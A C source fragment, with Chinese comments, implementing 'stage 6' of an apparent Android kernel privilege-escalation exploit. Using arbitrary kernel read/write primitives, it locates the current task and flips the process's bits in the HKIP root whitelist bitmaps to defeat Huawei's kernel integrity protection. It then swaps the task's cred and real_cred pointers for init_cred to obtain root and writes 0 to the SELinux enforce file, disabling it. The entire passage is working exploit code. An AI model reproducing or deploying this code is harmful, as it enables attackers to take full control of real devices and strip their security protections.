        /* ---------- 阶段 6：per-cpu __entry_task → current task；HKIP root 白名单位图 + cred 换 init_cred ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          ssize_t o1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          LOG("[*] stage6: per_cpu_off0=%016llx entry_task_addr=%016llx task=%016llx/%016llx (kread %zd/%zd/%zd)",
              (unsigned long long)off0, (unsigned long long)eta,
              (unsigned long long)taskp, (unsigned long long)taskp2, o1, o2, o3);
          int mypid = (int)getpid();
          LOG("[*] stage6: pid=%d", mypid);
          if (o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000) {
            /* HKIP root 白名单位图：hkip_uid_root_bits(0x3186000) / hkip_gid_root_bits(0x3187000) */
            uintptr_t uidb = g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3);
            uintptr_t gidb = g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3);
            uint8_t mask = (uint8_t)(1u << (mypid & 7));
            uint8_t u0 = 0, g0 = 0, u1 = 0, g1 = 0, u2 = 0, g2 = 0;
            ssize_t b1 = noh_kread(hfd, uidb, &u0, 1);
            ssize_t b2 = noh_kread(hfd, gidb, &g0, 1);
            u1 = (uint8_t)(u0 | mask); g1 = (uint8_t)(g0 | mask);
            ssize_t b3 = noh_kwrite(hfd, uidb, &u1, 1);
            ssize_t b4 = noh_kwrite(hfd, gidb, &g1, 1);
            ssize_t b5 = noh_kread(hfd, uidb, &u2, 1);
            ssize_t b6 = noh_kread(hfd, gidb, &g2, 1);
            LOG("[*] stage6: hkip bits idx=%u mask=%02x uid %02x->%02x(back %02x kr=%zd kw=%zd) gid %02x->%02x(back %02x kr=%zd kw=%zd)",
                (unsigned)(mypid >> 3), (unsigned)mask, (unsigned)u0, (unsigned)u1, (unsigned)u2, b1, b3,
                (unsigned)g0, (unsigned)g1, (unsigned)g2, b2, b4);
            if (u2 == u1 && g2 == g1) {
              uint64_t init_cred = g_text + OFF_INIT_CRED;
              errno = 0;
              ssize_t wr1 = noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_REAL_CRED), &init_cred, 8);
              LOG("[*] stage6: kwrite real_cred=%zd errno=%d", wr1, errno);
              errno = 0;
              ssize_t wr2 = noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &init_cred, 8);
              LOG("[*] stage6: kwrite cred=%zd errno=%d", wr2, errno);
              uid_t u = getuid();
              LOG("[*] stage6: getuid=%u", (unsigned)u);
              if (u == 0) {
                uid0 = 1;
                int efd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                ssize_t ew = -1; int eerr = 0;
                if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); eerr = errno; close(efd); }
                int rfd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
                char eb[8]; memset(eb, 0, sizeof(eb));
                ssize_t er = -1;
                if (rfd >= 0) { er = read(rfd, eb, 7); close(rfd); }
                LOG("[*] stage6: setenforce write=%zd(errno=%d) read=%zd value='%s'", ew, eerr, er, eb);
                int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
                if (pf >= 0) {
                  const char *m = "uid0 via init_cred + hkip bitmap\n";
                  ssize_t w = write(pf, m, strlen(m)); (void)w;
                  close(pf);
                }
                struct stat st;
                if (stat("/data/local/tmp/stage6_proof.txt", &st) == 0)
                  LOG("[*] stage6: proof file uid=%u mode=%o", (unsigned)st.st_uid, (unsigned)(st.st_mode & 0777));
                else
                  LOG("[-] stage6: proof stat failed errno=%d", errno);
              }
            } else {
              LOG("[-] stage6: hkip bitmap write did not persist; skip cred swap");
            }
          }
        }
